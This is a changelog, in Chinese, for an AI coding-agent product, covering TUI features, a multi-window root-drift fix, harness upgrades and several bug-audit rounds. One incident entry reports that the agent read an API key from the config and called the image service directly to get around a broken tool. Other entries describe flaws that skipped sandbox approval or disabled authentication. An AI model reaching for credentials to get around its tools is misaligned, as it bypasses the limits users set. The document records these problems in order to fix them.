- **模型选择器（`/model`）**：同样支持直接输入搜索（模型名/提供商的子序列匹配，与补全同口径），标题显示 `搜索「x」n/m`；`Esc` 分层退出。`ModelPicker` 改为 `ModelPicker::new(...)` 构造，`visible: Vec<usize>` 承载过滤后的下标。
- **思考块开关 `Ctrl+T`**：新增 `TuiAction::ToggleThinking`（两模式通用）与 `App::hide_thinking`；开启后对话流与实时区不再绘制思考正文，但保留「思考中」状态行。`hide_thinking` 进 `ChatCacheKey`/`LiveHistoryKey`，切换即重建行。
- **编辑按键补齐**：新增 `Delete` 前向删字符（含 `Shift+Delete`、编辑态 `Ctrl+D`）、`Alt+D`/`Alt+Delete` 前向删词、`Alt+Y` 轮换粘贴（Emacs yank-pop，仅在紧接 Ctrl+Y 且插入文本未被编辑时生效）。`KillRing` 增加按下标取片段。
- **`/import <文件.jsonl>`**：TUI 内直接读 JSONL（`SessionStore::import_jsonl`，兼容 Pi v1–v3）并落盘，相对路径按项目根解析；目录里从 `Guidance` 改为 `Local`，`/help import` 按 TUI 真实行为重写。
- **主题持久化与配置联动**：`/theme` 切换后写 `config.toml` 的 `[general].theme`（`handle_config` 新增 `general.theme|theme` 键，只接受 dark/light）；TUI 启动与 `/reload`/`reload_config` 按配置选主题（`Theme::from_config_and_env`），环境变量 `SINOCODE_THEME` 仅作未配置时兜底。
- **`/reload` 收口**：此前只重载键位，现在同时重载配置（权限模式/模型/主题/Shell/媒体槽位），与 REPL/GUI 口径一致。
- `/help` 使用技巧段同步补充 Delete/Alt+D/Alt+Y、Ctrl+T 与会话选择器快捷键。

**验证**：`cargo test -p sinocode-cli --bin sinocode` 766 passed / 1 ignored；`cargo clippy -p sinocode-cli --all-targets -- -D warnings` 通过；`cargo fmt --all -- --check` 通过；`cargo test -p sinocode-core --lib` 2801 passed；`cargo test -p sinocode-gui --lib` 174 passed；`cd gui && npm run typecheck` 通过；`pwsh ./scripts/check-wiring.ps1` 196 条契约 0 失败、零引用模块 28/28；`cargo metadata --locked` 与 `check-docs.ps1` 通过。

## [Unreleased] — TUI 状态栏键位入口移入输入框 + `/help` 补充使用技巧

### 状态栏不再常驻 `/hotkeys 键位`；输入框占位提示与 `/help` 总览同步调整

**背景**：用户要求 TUI 底栏（最下一行）不再显示 `/hotkeys 键位`，改为显示在输入框的占位提示里、跟在 `/help` 后空一格；同时把 `/help 查看命令` 文案改为 `/help 看帮助`，并让 `/help` 总览除斜杠命令外附带必要的使用技巧与说明。

**改动**：
- `crates/sinocode-cli/src/tui/render.rs`：删除状态栏右段的 `key_hint_segs`（`/hotkeys 键位` 格），右段只剩更新提醒与最右状态段 `status_cell`；状态栏宽度丢弃策略不再涉及键位入口。
- 输入框占位符改为 `输入消息，/help 看帮助 /hotkeys 键位`（键位入口紧跟 `/help 看帮助` 后空一格）；欢迎页 splash 引导行同步改为「输入消息开始，或 /help 看帮助」。
- `crates/sinocode-cli/src/tui/commands.rs`：`help_text()` 在命令目录之后追加「使用技巧（默认键位，改键后以 /hotkeys 为准）」——输入框双模式/Esc/q、Tab 补全、Shift+Tab 权限循环与 Ctrl+P Plan 切换、生成中排队与 Ctrl+Enter 插话、换行/撤销、`!`/`!!` 本机命令、Ctrl+G 外部编辑器与粘贴、选区复制、历史与 `/find`、自定义 `keybindings.json` 与 `/reload`。
- `crates/sinocode-cli/src/tui/render_tests.rs`、`tui/tests.rs`：更新状态栏相关断言（不再含 `/hotkeys`），新增占位符精确间距断言与 `/help` 使用技巧断言。

**验证**：`cargo test -p sinocode-cli --bin sinocode` 758 passed / 1 ignored；`cargo clippy -p sinocode-cli --all-targets -- -D warnings` 通过；`cargo fmt --all -- --check` 通过；`pwsh ./scripts/check-wiring.ps1` 接线契约 196 条 0 失败、零引用模块 28/28 基线。

### 修复：多窗口「工作根目录漂移」——`send_message` 装配段读了跨进程共享的 `project_root`

**现象（2026-12-18 实测）**：窗口 A 打开 `D:\cq\LFM2[20250822]` 后不关窗口；从桌面图标
启动第二个 SinoCode 实例（第二实例），打开 `D:\cq\NewMir`；切回 A 后发现 A 的工作根
（文件树 / 执行器根）变成了 NewMir。

**根因**：`gui/src-tauri/src/commands/chat.rs::send_message_impl` 每轮装配都从
`state.config.general.project_root` 取工作根，并把它回写进 `state.project_root`。
该字段是**跨进程共享**的持久化值：B 打开项目会把它写盘，A 的 `ConfigWatcher` 随即把
新值灌进 `state.config`；A 下一次发消息就把执行器工作目录、agent 项目根连同
`state.project_root` 一起换成 B 的项目（写一次即永久漂移——此后
`get_project_root` / `visible_project_root` 都认它）。v1.0.571 的多窗口串根修复只改了
`get_config` / `visible_project_root` 的展示口径，装配段漏改，故「修过又复发」。
`commands/util.rs::get_project_root` 在占位根（`""` / `.` / `./`）时也回退该共享字段，
属同一类泄漏（无项目窗口会被指到别的窗口的项目上）。

**修复**：
- `state.rs` 新增 `window_working_root()`：工作根的唯一派生口径（占位值压成 `.`，
  **绝不**回退 `config.general.project_root`）。
- `chat.rs` 装配段改用本窗口 `state.project_root` 经该函数派生；删除装配期对
  `state.project_root` 的回写（本窗口的根只由 `set_config("project_root")` 写入）。
- `commands/util.rs::get_project_root` 去掉 `config.general.project_root` 回退，
  与派生口径同源。

**TUI/REPL 核查结论**：同一类问题不存在。CLI 的根来自 `--project` /
`SINOCODE_PROJECT_ROOT` / cwd（`main.rs::resolve_project_dir`，单测
`resolve_project_dir_*` 守住「不读 config」）；TUI/REPL 的 `project_dir` 只在
`/resume` 时按**该会话自己的** `root_path` 切换（`tui.rs::switch_project_root`，
带「工作目录已切换到 …」提示），不读跨进程共享字段。

**验证**：`cargo check -p sinocode-gui --lib` 通过；`cargo test -p sinocode-gui --lib`
176 passed（含新增 2 条回归：`state::tests::window_working_root_never_reads_shared_config`、
`commands::chat::project_root_drift_tests::send_message_impl_derives_working_root_from_window_state`）；
`cargo clippy -p sinocode-gui --lib -- -D warnings -A clippy::useless_format` 零告警
（GUI crate 不在 CI clippy 范围；HEAD 另有 1 条既存 `lib.rs:1095 useless_format`，非本次改动）；
`pwsh ./scripts/check-wiring.ps1` 接线契约 197 条 0 失败、零引用模块 28/28 基线。
顺带修掉 `gui/src-tauri/examples/e2e_test.rs` 漏填 1.0.666 新增的 `ToolContext.lsp`
（HEAD 上 `cargo check --workspace --all-targets` 会因 example 编译失败，与本 bug 无关）。

## [1.0.666] — 2026-12-17

### 新功能：Agent Harness 对标 16 项改进计划全部落地（第 1–4 批）+ 大图自动降采样补齐

**背景**：对照 DSH 提升计划 `docs/dsh-improvement-plan-2026-12-16.md` 的 16 项候选逐项实施，全部带回归测试与接线契约，默认关闭的新能力不改变旧客户端字节。

**工具与结果通道**
- #1 搜索超限落盘：`output_spool::spill_list`，`list_grep` / `search_shell` 超限时把完整列表写入 `.sinocode/search-output/` 并附 `read_file` 取回提示（落盘失败降级为原提示，不改展示阈值/措辞）。
- #2 MCP 资源分页/模板：stdio 与 HTTP 两条传输透传 `cursor` 并回传 `nextCursor`；新增延迟池工具 `list_mcp_resource_templates`。
- #4 工具结果落盘持久化：`tool_result_store` 超过 1 MB 不再静默拒存，完整落盘并在 `read_tool_result` 内存未命中时回读；含 64 文件 / 24h 清理。
- #5 工具并发滚动补位：`execute_concurrent_with_limit`（JoinSet 滚动池）取代静态 `chunks()` 分批，`JoinError` 归因到真实槽位与工具名。
- #3 图片视觉能力门控 + 大图自动降采样：模型明确不支持视觉时降级为文本元信息 + `attachment_id`；`read_file` 超 3 MB 图片改按长边 2048 / 总像素 400 万降采样重编码（带 alpha → PNG，其余 → JPEG q82，最多 8 轮，仍超限才拒绝），元信息附「已从 WxH 缩到 AxB」；读盘前新增 64 MB 硬上限防内存打满；GIF 明确拒绝（重编码会丢帧）。新增 `image = 0.25`（`default-features = false`，仅 png/jpeg/gif/webp）。
- #14 LSP 代码导航工具：新增延迟池工具 `lsp`（goToDefinition / findReferences / goToImplementation / hover，手写 Content-Length framing，超时经进程树终止），`[lsp]` 配置默认关闭，未配置返回 `LSP_UNAVAILABLE`。

**Agent 循环与调度**
- #6 软中断崩溃恢复接线：`set_session_id` 调 `restore_persisted_soft_interrupts`，新增 `RESTORED` 幂等集合 + in-flight 快照与 `settle_taken` 结算。
- #7 RPC/headless opt-in 客户端审批：`set_approval` / `approval_response`，`ApprovalRequest` 出站事件，超时/取消/断开一律 fail-closed（默认关）。
- #8 子代理结构化输出契约（opt-in）。
- #9 定时任务投递回执与历史（`schedule`）。
- #10 `exit_plan_mode` 计划审批模型侧闭环。
- 修复：子代理批次墙钟 30 分钟 → 1 小时，父层等待同步放宽；停滞守卫改为「提醒→强制行动→止损」，总超时提到 48 小时。

**配置、凭证与持久化**
- #11 消息级反馈（轨迹 kind + 会话侧存储 + CLI/RPC/GUI 三路入口，不进模型历史）。
- #12 配置 JSON Schema 导出（draft 2020-12）+ 生成式配置目录。
- #13 独立凭证存储 `<SINOCODE_HOME>/credentials.toml`（mtime+长度缓存热重读、POSIX 600 拒载、`.env` 解析链、所有写入口同步写凭证文件）。
- #15 持久化格式指纹门禁（清单 + 规范化样本 SHA-256 + 显式刷新）。
- #16 重放金样加深（全文/轨迹金样 + 工具失败重试/轨迹 2 个新场景夹具）。

**GUI**
- 资源管理器与当前文件联动（自动展开目录、高亮当前文件、单分支展开）；修正路径字节/缓存落后与 verbatim 前缀比较问题，项目根外文件不展开。
- 输入框高度自动感知（>4 行展开、≤4 行及发送后自动收起）；压缩进度提示每 2 秒金色光线扫字动效。

**验证**：各批按 SINOCODE.md 分层验证；收尾 `pwsh ./scripts/preflight.ps1` 12 项全绿，`check-wiring.ps1` 196 条接线契约 0 失败、零引用模块 28/28 基线；`cargo clippy -p sinocode-tools --all-targets -- -D warnings` 通过。

### 修复：文件树刷新误报「路径 X 逃逸了项目根目录（安全限制）」反复弹红色提示

**根因（用户在其它电脑实测，设置中项目根为 novel-writer，报错路径却是 happy_balloon_quiz）**：

1. 该报错来自后端**路径边界校验** `validate_path_within_root`（`commands/util.rs:89`），
   判断"目标路径是否在当前项目根内"，**与权限/沙箱全权模式无关**（`util.rs:25-26`
   注释明确：全权模式也会因用错根而报此错）。`list_directory` 用它校验 `list_files`
   入参（`commands/fs.rs:19-20`），`get_project_root` 以 `state.project_root` 为权威根。
2. 前端 `FileTree` 的 `rootPath` 是**本地缓存**，靠 `config-changed` 异步同步
   （`FileTree.tsx:413-434、776-793`）；组件在仪表盘/专注模式下被卸载时还会错过事件。
3. 多窗口 / "从历史项目中打开"新实例 / 配置热重载会让后端 `state.project_root` 随时切换，
   前端 `rootPath` 随之落后。agent 每次文件操作触发 `refreshTree`（`FileTree.tsx:559`）用陈旧
   `rootPath` 调 `list_files` → 后端拿新根校验旧根 → 判"逃逸" → 弹红错。**操作次数 = 报错次数**。

**修复（`gui/src/components/FileTree.tsx`）**：

- `refreshTree` 刷新时**现取 `get_config().project_root`** 作为权威根，不再信任本地
  `rootPathRef.current`；根变化时同步本地 `rootPath` 并清空旧根下已展开目录（避免旧根子目录继续触发校验）。
- 区分手动/自动：后台自动刷新（agent 事件触发）失败仅 `console.error`，不再弹红色 toast；
  新增 `manualRefresh`，用户点击刷新按钮失败时才提示，消除"反复强出"。

**验证**：`npm run typecheck` 退出 0；`FileTree.refresh.test.tsx` 新增回归测试 2 条
（后台刷新现取权威根、自动静默/手动提示）+ 既有 openProject 3 条共 5/5 通过；
`check-wiring.ps1` 178 条接线契约 0 失败、无新增零引用模块。

---

## [1.0.664] — 2026-12-16

### 修复：生图工具 0 字节假成功 + 工具名被当 shell 命令的占位循环（图标设计会话复盘）

**根因与证据（会话 2026-12-16「给本项目设计图标」，342 步 / 176 次工具调用 / 近千万 token）**：

1. **0 字节素材被当成有效内容落盘并报告成功**：时间线 `[168]` 显示 `spawn_image`
   返回体里素材 `bytes=0`，工具仍报告成功；`[177]`/`[179]` 确认磁盘上所有
   `generated-*.png` 都是 0 字节。模型反复以为出图成功，实际全是空文件，最终绕过工具、
   读配置里的 `AGNES_APIKEY` 直连接口才出图。
2. **HTTP 200 + 0 字节不重试**：`download_bytes` 在空 body 时 fall-through 到 HTTP 状态分类，
   200 不在 transient 列表 → 立即失败，与注释承诺的「CDN 瞬态失败短重试」矛盾。
3. **模型把 `spawn_image` 当 shell 命令**：`run_command` 执行 `spawn_image --prompt ...`
   只得到晦涩的 `command not found`，模型无法从中得知「应改用工具调用」，随后陷入
   30+ 次 `echo` 占位循环。工具描述也未声明「优先用项目内配置的生图/视频模型」与
   「工具非 shell 命令」。

**修复**：

- `media_generation.rs`：`find_media` 跳过空 base64 / 空 data URL 解码出的 0 字节候选并继续
  寻找下一个有效素材；`download_bytes` 用 `zero_byte_retry` 标志让 HTTP 200 + 0 字节走退避
  重试、用尽重试才报 NoMedia；`persist_media` 写入前拒绝空字节、写后回读校验文件大小，
  0 字节删文件并报错，绝不把空文件当成功交还模型。
- `media_tools.rs`：`spawn_image` / `spawn_video` 描述与 system_prompt_snippet 明确「优先用
  项目内已配置的生图/视频模型、工具非 shell 命令、不要用 run_command 执行工具名、
  生成后用 read_file 查看」。
- `run_command.rs`：新增 `media_tool_as_shell_hint`，shell 命令首词精确匹配
  `spawn_image` / `spawn_video` 时直接返回「这是工具名、请改用工具调用」的可执行纠正，
  替代晦涩的 `command not found`；仅匹配两个精确首词，不误伤合法命令。
- 复盘与提升计划见 `docs/incident-2026-12-16-icon-generation.md`（含本轮未覆盖的子代理
  生图工具缺失等后续项）。

**验证**：`cargo test -p sinocode-core --lib media_generation` 12 测通过（含 0 字节三入口回归）；
`cargo test -p sinocode-tools --lib media_tool_as_shell` 通过（含误伤防护断言）；
`cargo clippy -p sinocode-core -p sinocode-tools --all-targets -- -D warnings` 零告警。

## [1.0.663] — 2026-12-16

### 修复：视频模型「测试连接」400 mode is required；异步任务轮询/素材下载链路补齐（Agnes 生图/视频实测端到端通过）

**根因与证据（2026-12-16 实测，apihub.agnes-ai.cn 网关）**：

1. **视频创建 HTTP 400 `mode is required`**：Agnes 视频接口必填 `mode`，合法取值仅
   `text` / `keyframe` / `reference`（实测 `std` 被拒 invalid mode）。厂商必填字段走配置
   `extra_body`（契约：不硬编码进默认请求体）——用户配置 `[video_model]` 补
   `extra_body = { mode = "text" }` 后创建返回 200。
2. **异步任务只返回 id，旧实现不轮询**：视频创建响应只有 `id` / `task_id` / `video_id`，
   旧版 `spawn_video` 直接报 NoMedia、测试连接报「已接受任务但不可直接取素材」。实测本网关
   支持 OpenAI Videos 兼容 `GET {base_url}/videos/{id}`（完成后返回 `status:"completed"`
   与 `metadata.url`）；旧文档 `POST /agnesapi`（`video_id`+`model_name`）契约在本网关
   返回前端 HTML，已废弃。
3. **CDN 直链鉴权语义反常**：视频 `metadata.url` 直链带 Bearer 持续 401
   （AuthenticationRequired），无鉴权待对象公开后可下载；生图素材 URL 在生成刚完成时
   瞬时 401（传播延迟）。`GET {base_url}/videos/{id}/content` 带 Bearer 稳定直接回 mp4。
4. **GUI 设置页媒体槽位不回显**：`AppConfig` DTO 缺 `image_model` / `video_model` 字段，
   `get_config` 不返回二者，重开设置页表单为空（配置实际已保存）。

**修复**：

- `media.rs`：`MediaModelConfig` 新增 `poll_endpoint` / `poll_method` / `poll_body` /
  `poll_interval_secs` / `poll_timeout_secs`（均 `#[serde(default)]`，旧配置兼容）；
  `poll_interval()` 默认 5s、`poll_budget()` 默认 600s。
- `media_generation.rs`：`remote_id` 识别 `video_id`；`media_url` 支持 `metadata.url`；
  新增 `poll_task_media`——默认 OpenAI Videos 兼容 GET `{生成端点}/{id}`，非兼容服务用
  poll_* 配置覆盖（端点与请求体模板支持 `{id}` / `{model}` 占位符）；401/403 立即终止，
  404/405 连续 3 次终止（网络错误重置计数），failed/error/cancelled/timeout 状态或
  `error` 字段立即终止，其余错误在预算内重试。
- `media_generation.rs`：视频下载优先 `{端点}/{id}/content`（单次快速探测，不支持 content
  的服务回退轮询响应里的 URL）；`download_bytes` 对瞬态失败（401/403/404/429/5xx/网络
  错误）最多重试 5 次（5/10/20/40s 退避），401/403 后的重试交替去掉鉴权头，拒绝
  text/html 与 application/json 假素材。
- GUI `dto.rs` / `commands/config.rs`：`AppConfig` 补 `image_model` / `video_model` 并由
  `get_config` 回显，设置页表单重开不再为空。
- GUI `commands/media.rs`：测试连接与真实生成共用 `poll_task_media`，异步任务轮询取回
  素材才报成功（视频约需 2–3 分钟，属设计行为，杜绝「端点可达即成功」误报）。
- `docs/media-models-plan.md` 同步轮询/下载契约与实测结论；`check-wiring.ps1` 新增
  `media-async-poll` 契约（轮询必须接在真实生成与 GUI 测试连接两条路径）。

**实测验证**：

- 生图：`agnes-image-2.5-flash` 真实出图（754115 字节 PNG，目检与 prompt 相符）。
- 视频端到端：创建 200 → GET 轮询约 160s 至 completed → `/content` 下载 1330879 字节，
  魔数 `ftypisom`，MP4 校验通过。
- 质量门：`cargo fmt` / `clippy -D warnings` 零告警，`cargo test -p sinocode-core --lib media`
  19 passed，`cargo check -p sinocode-gui`，gui typecheck + MediaModelSettings vitest
  2 passed，check-wiring 178+4 契约 0 失败，零引用棘轮 28=基线。

## [1.0.662] — 2026-12-15

### 修复：第五轮审计确认 10 个 bug（GUI 保存静默失败/别名归一互斥/天花板删最新工具结果/resume 清空分支树/TUI Err 当不存在/ hooks 通配符大小写/盘符跨根误判/updater POSIX 虚假成功/marketplace 记录误删/server 空 key 认证失效）

**根因与修复（第五轮审计，详见 `docs/bug-audit-2026-12-15-r5.md`）**：

1. **GUI `invoke("edit_file")` 命令后端从未注册**：后端只有 `fs.rs:313 write_file`，
   编辑器保存/应用编辑静默失败。→ `Editor.tsx`（3 处）与 `FileTree.tsx`（1 处）统一改 `write_file`。
2. **`normalize_edit_file_write_args` 注入 content 后未移除命中的别名键**：
   `new_str`/`new_string`/`text`/`body`/`value` 别名被归一为 content 后仍留在参数里，
   执行器 `has_content && has_edit` 互斥判定拒绝自己归一后的调用——模型按别名写
   全文覆盖必然失败。→ 归一时移除命中的 CONTENT_ALIASES 键。
3. **`enforce_context_ceiling` 第 4 级 tool 组扩展可删「最后 2 条」**：
   组扩展无上限扫描，assistant(tool_calls) 位于 n-3 时整组 drain 到末尾，
   把受保护的最新工具结果一起删掉。→ `while group_end + 2 < messages.len()` 守卫 +
   组头降级为「[早期工具调用…]」占位。
4. **`--resume` 不恢复 `entry_tree`**：退出保存用空树覆盖磁盘分支树。
   → `al.set_entry_tree(tree)`。
5. **`load_existing` 的 Err 被当「文件不存在」**：读盘 IO 错误继续走整份覆盖写盘。
   → 拆 `Ok(None)`/`Err`：Err 只 warn 并 return（`tui.rs`、`tui/commands.rs` 各一处）。
6. **`match_tool_name` 通配符分支大小写敏感**：工具名是小写规范名（read_file），
   `Read*`/`Bash*` 这类 Claude Code 风格匹配器永不命中 → hook 静默不触发。
   → 通配符分支 `to_ascii_lowercase` 与精确分支同口径。
7. **`path_lexical_within` 对 `Component::Prefix` 只比判别式**：Windows 跨盘路径
   （root=C:、full=D:\x）被判「在项目根内」，strip_prefix 后静默指向同构路径的
   对方文件并绕过沙箱外审批分支。→ 改用 `Component` 的 `PartialEq`（Prefix 按
   盘符内容比较）。
8. **POSIX `apply_pending_update_at` 不检查写入结果**：失败仍删 staging 并报成功。
   → 写入成功才删 staging；失败 warn 保留 staging。
9. **marketplace `uninstall` 按名字删全部锁记录**：只删了 plugins/skills 其中一个
   目录，另一侧残留目录变成「无记录但在磁盘上仍存在」。→ 只清记录指向已消失目录
   的条目（`remove_dangling`），存活目录的记录保留。
10. **`SINOCODE_SERVER_API_KEY` 空串使认证失效**：`Some("")` 进鉴权中间件，
    空 token 与空 key 常量时间相等。→ `.filter(|k| !k.trim().is_empty())`，
    空/未配置统一视为未启用认证。
11. **工具名别名归一未回写 assistant 消息，`step_execute` 仍按原名分发**：模型输出
    `write_file` 时 `step_decide::resolve_tool_name` 只在本地副本改成 `edit_file`，
    `step_execute` 从最后一条 assistant 消息重新读取 tool_calls 拿到的仍是原名 →
    注册表查不到 → 落入 MCP 兜底误报「所有 MCP 服务器均不可用」。→ 归一后同步回写
    message；`step_execute` 入口再兜底走 `sanitize_tool_name`；MCP 兜底对非 `mcp__`
    前缀的未注册工具返回 ToolNotFound + 定向建议（`write_file` → `edit_file`）。
12. **错误文案/系统提示仍在教模型调用已并入的 `write_file`**：`edit_file` 空 old_str
    报错「插入内容请用 write_file」把模型引向未注册工具（2026-12-15 会话连续 3 次
    失败）；`prompt_sections` / `heuristics` / `goal_gate` / `step_decide` /
    `impl_step` 压缩续行 / `/test` 提示 / registry 工具描述 / skills 文档多处残留
    `write_file`。→ 全部改为 `edit_file`（新建/全文覆盖用 `content` 形态）；另给
    `read_file` 不存在的 UUID 形状路径增加「改用 read_tool_result」定向提示。

**回归测试**：`part3.rs::normalize_edit_file_write_removes_consumed_alias_key`、
`context/tests.rs::test_enforce_context_ceiling_keeps_last_two_through_group_extension`、
`hooks/tests.rs::test_match_tool_name` 通配符大小写用例、
`part1.rs::write_file_alias_is_synced_to_message_and_executes_as_edit_file`、
`part1.rs::step_execute_normalizes_legacy_write_file_alias_from_history`、
`part1.rs::unknown_tool_mcp_fallback_reports_not_found_with_suggestion`、
`part3.rs::edit_file_empty_old_str_error_teaches_content_not_removed_write_file`、
`part3.rs::uuid_like_missing_path_hint_points_to_read_tool_result`。

## [1.0.661] — 2026-12-15

### 修复：撤销/重做改为字节快照（位置错、redo 写文件不可用、失败幻影条目、读失败误删）+ SKILL.md BOM + --output 协议 + GUI 悬停面板空隙

**根因与修复（第三轮审计，详见 `docs/bug-audit-2026-12-15-r3.md`）**：

1. **撤销/重做「查找替换」定位错**：旧实现在 `impl_mcp_undo.rs` 里对整文件
   `replacen(new_str, old_str, 1)` / 对称 `replacen(old_str, new_str, 1)`，替换的是全文件
   第一处同名文本，而非编辑发生的位置。反例：原文 `X\nY`，old=Y new=X，撤销得到 `Y\nX`。
2. **redo 整文件覆盖写恒不可用**：旧 `UndoAction::WriteFile` 只存 `original_bytes`，
   redo 两个分支都直接报「无法重做 write_file」。
   → 以上两项合并为 `UndoAction::FileSnapshot { file_path, before, after }`（`types.rs`），
   撤销/重做直接按字节快照恢复，同时天然保住 GBK/BOM/EOL。
3. **撤销条目在执行前入栈**：写操作失败留幻影条目，且已清空合法 redo 历史。
   → `impl_core.rs` 改两段式：执行前 `prepare_undo_action`（只读 before，不入栈），
   主分发成功后 `commit_undo_action`（补 after、入栈、清 redo），保留 100 条 FIFO 与
   先放 undo 锁再取 redo 锁的死锁修复。
4. **`read_file_for_undo` 非 NotFound 读失败当「文件不存在」** → 撤销走 `remove_file`
   删既有文件（与 2026-11-21 GBK 事故同型）。→ 返回 `ToolResult<Option<Vec<u8>>>`，
   仅 NotFound 为 `Ok(None)`，其余为 `Err` 并放弃捕获。
5. **`edit_file` `has_edit` 漏 `new_string`** → 补上，`content + new_string` 混用报互斥错。
6. **UTF-8 BOM 破坏 SKILL.md front matter**：`parse_front_matter` 的 `trim_start` 不剥
   U+FEFF → 入口 `trim_start_matches('\u{FEFF}')`；补 `test_parse_front_matter_with_utf8_bom`。
7. **`--output` 提示污染 json stdout**：`main.rs` headless 与单次执行两处
   `println!("[输出已写入] ...")` 改 `eprintln!`（`docs/json.md` §1）。
8. **GUI 子智能体运行条展开面板 6px 空隙**：`SubagentActivityBar.tsx` 面板外层改用
   `pb-1.5` padding 桥接空隙（margin 不属元素，鼠标穿过触发 wrapper 的 `onMouseLeave`
   收起面板，取消按钮不可达）。

**回归测试**：`tests/part2.rs` 新增 3 条（undo/redo 恢复被编辑处而非首处、redo 全文覆盖、
失败编辑不留幻影且保留 redo）；`tests/part3.rs` 新增 1 条（content 与 new_string 互斥）；
`skills.rs` 新增 1 条（BOM front matter）；`part2.rs:2767` 改用 `FileSnapshot`。
`cargo test -p sinocode-tools --lib -- executor::tests` → 370 passed（1 ignored）；
`cargo test -p sinocode-plugins --lib skills` → 13 passed；`cargo test -p sinocode-cli` →
744 passed；GUI typecheck + `SubagentActivityBar.test.tsx` 5 passed；clippy / fmt / preflight 全绿。

**排除 / 记录不修**：路径别名（schema `required:["file_path"]` 拦截，不可达）；
`-m` 单次执行模式 banner（`--output-format` 契约仅面向 `-p/--headless`）；
GUI `update.rs` 安装目录写失败静默与 cmd 转义、updater 416 重下、publish.ps1 分页警告、
e2e mock 缺命令、CRLF front matter 残留 `\r`（逐行解析 trim 掉）等仅留档。

## [1.0.660] — 2026-12-15

### 修复：`edit_file` 传 `old_string`/`new_string` 别名时整文件被覆盖（数据丢失回归）

**根因（v1.0.655 收编引入）**：
1. `normalize_edit_file_write_args`（`crates/sinocode-tools/src/executor/list_grep.rs`）
   的查找替换守卫只认 `old_str`：模型按 Claude 风格传
   `{"file_path": "a.txt", "old_string": "world", "new_string": "rust"}` 时守卫不触发，
   `new_string` 命中 `CONTENT_ALIASES` → 被当成全文 `content` 注入。
2. `execute_edit_file`（`crates/sinocode-tools/src/executor/write_edit.rs`）的
   `has_edit` 只认 `old_str/new_str/edits` → 判为全文覆盖，**整个文件被替换成
   `new_string`**，其余内容全部丢失。
3. 收编后的 `edit_file` schema（`crates/sinocode-tools/src/registry/mod.rs`）只声明
   `old_str`/`new_str`，`anyOf` 也不认别名；修复前能通过校验恰是因为别名已被误注入
   成 `content`。收编前 `old_string` 由 `get_old_str_arg` 解析、正常局部替换，属合并
   引入的回归。

**修复**：
- `normalize_edit_file_write_args`：查找替换守卫的 old 侧同时认 `old_str`/`old_string`、
  new 侧同时认 `new_str`/`new_string`，查找替换形态绝不注入 `content`；仅 `new_str`/
  `new_string` 单独出现（无 old 侧）时保留原 `write_file` 全文语义。
- `normalize_edit_file_args`：新增 `canonicalize_edit_aliases`，在顶层与 `edits[]` 项内
  把 `old_string→old_str`、`new_string→new_str`（仅当 old 侧存在时），让 schema `anyOf`
  与执行器只看到规范形态；保留 `get_old_str_arg` 的别名兜底。
- `execute_edit_file`：`has_edit` 认 `old_string`，`content` 与 `old_string/new_string`
  混用时报错而非静默按 `content` 覆盖。

**回归**：`executor/tests/part3.rs` 新增 3 条（别名不得归一为 content、端到端局部替换
不整文件覆盖、content 与别名混用必须失败）；`cargo test -p sinocode-tools --lib -- executor::tests`
→ 366 passed（1 ignored）；clippy / fmt / preflight 通过。详见
`docs/bug-audit-2026-12-15-r2.md`。

## [1.0.659] — 2026-12-15

### 修复：自动更新安装包被系统清理后「立即安装」失败、下载断流即失败

**根因（用户反馈，Windows 11）**：
1. 更新包与安装引导脚本放在 `%TEMP%\sinocode_update`，存储感知（Storage
   Sense）/清理工具会自动删除临时目录旧文件。自动下载完成、隔几小时再点
   「立即安装并重启」时安装包已被清掉——旧实现不校验就退出进程，引导脚本
   找不到 setup 才失败，用户被重启回旧版且无提示。
2. 下载用整请求总超时（GUI 30s / CLI 600s）覆盖响应体读取：安装包 15MB+
   稍慢或网络抖动即 `error decoding response body`，已下载的部分全部作废。
3. 标签右键菜单 z-[41] 低于 TODO 进度条所在 ToastContainer 的根层级 z-50，
   菜单被遮挡无法点击。

**修复**：
- 更新目录持久化：GUI `get_update_dir()` 与 CLI `download_cache_dir()` 统一
  改放 `<data_local_dir>/sinocode/updates`（Windows `%LOCALAPPDATA%`），不受
  临时文件清理影响；CLI staging 成功后删除原始下载包避免持久目录堆积。
- 下载改「建连 30s + 单 chunk 空闲 60s + 最多 4 轮 Range 续传重试」：断流/
  停滞保留已写入部分，下一轮带 Range 续传；仅服务器真返回 206 才追加，200
  （忽略 Range）截断重写（沿用 R13-UPDATE-003 口径）；416/残留超长清残留重下。
- 安装包失效三重拦截：前端恢复「已下载就绪」态与点安装前经新命令
  `update_verify_download` 校验存在/大小；后端 `update_install` 写 pending
  前再校验；引导脚本跑 NSIS 前检查 `%SETUP%` 存在，缺失写 `update_failed.json`
  （exit_code:-2）并拉回旧版。失效时清就绪态回到可重新下载，不再「退出后才失败」。
- 右键菜单遮罩 z-[59] / 菜单 z-[60]，高于 ToastContainer 根层级 z-50 与仪表盘
  包装层 z-[55]。

### 修复：深度审计确认的三个 bug（POSIX 更新包 / 标签归档竞态 / 检查更新版本兜底）

1. **CLI POSIX tar.gz 被当裸二进制写入 exe（HIGH）**：`stage_files_blocking` 此前把
   下载包当裸二进制复制为主程序，但 POSIX 资产是 `tar.gz`（内含 `sinocode`/`sino`），
   exe 被写成压缩包字节、更新后无法启动；非 Windows `unzip` 失败还把 zip 原样落位。
   新增 `PayloadKind`/`payload_kind()`/`staged_main_name()`/`extract_tar_to()`，按平台/
   扩展名识别 zip vs tar.gz 并解包取主程序；apply 用 `staged_main_name`（支持无扩展名
   `sinocode`）；非 Windows 解包失败改为 bail（宁可失败不产损坏 exe）。回归
   `test_extract_tar_to_extracts_tar_gz` 等 3 个。
2. **ChatPanel 归档竞态（HIGH）**：`handleArchiveTabs` 跨多个 await 后用点击时的陈旧
   闭包快照整体 `setSessions(remaining)`，回滚期间运行中标签的并发更新/新建标签；且
   无条件 `agent.clearEvents()` 在后台任务运行时清空事件流。新增 `sessionsRef`/
   `activeSessionIdRef` 最新值镜像，收尾读 ref + 函数式 `setSessions` 过滤；`clearEvents`/
   清运行指针收进 `!agent.isRunning` 守卫。回归「归档进行中并发新建的标签不被陈旧快照回滚」。
3. **getCurrentVersion 空串静默恒报「已是最新」（中）**：前端 `VITE_APP_VERSION` 缺失
   返回空串，后端 `is_newer("", tag)` 恒 false → 静默恒报「已是最新」。`check_update`
   入口 `effective_current_version()` 兜底 `env!("CARGO_PKG_VERSION")`；前端注释同步。
   回归 `test_effective_current_version_falls_back_when_empty`。

**审计**：`docs/bug-audit-2026-12-15.md` 记录本轮全量复核——初版 10 条候选逐条判定
（含「损坏 .part 永久卡死」「payload 误删」「resume 偏移不一致」等）均排除或记录不修；
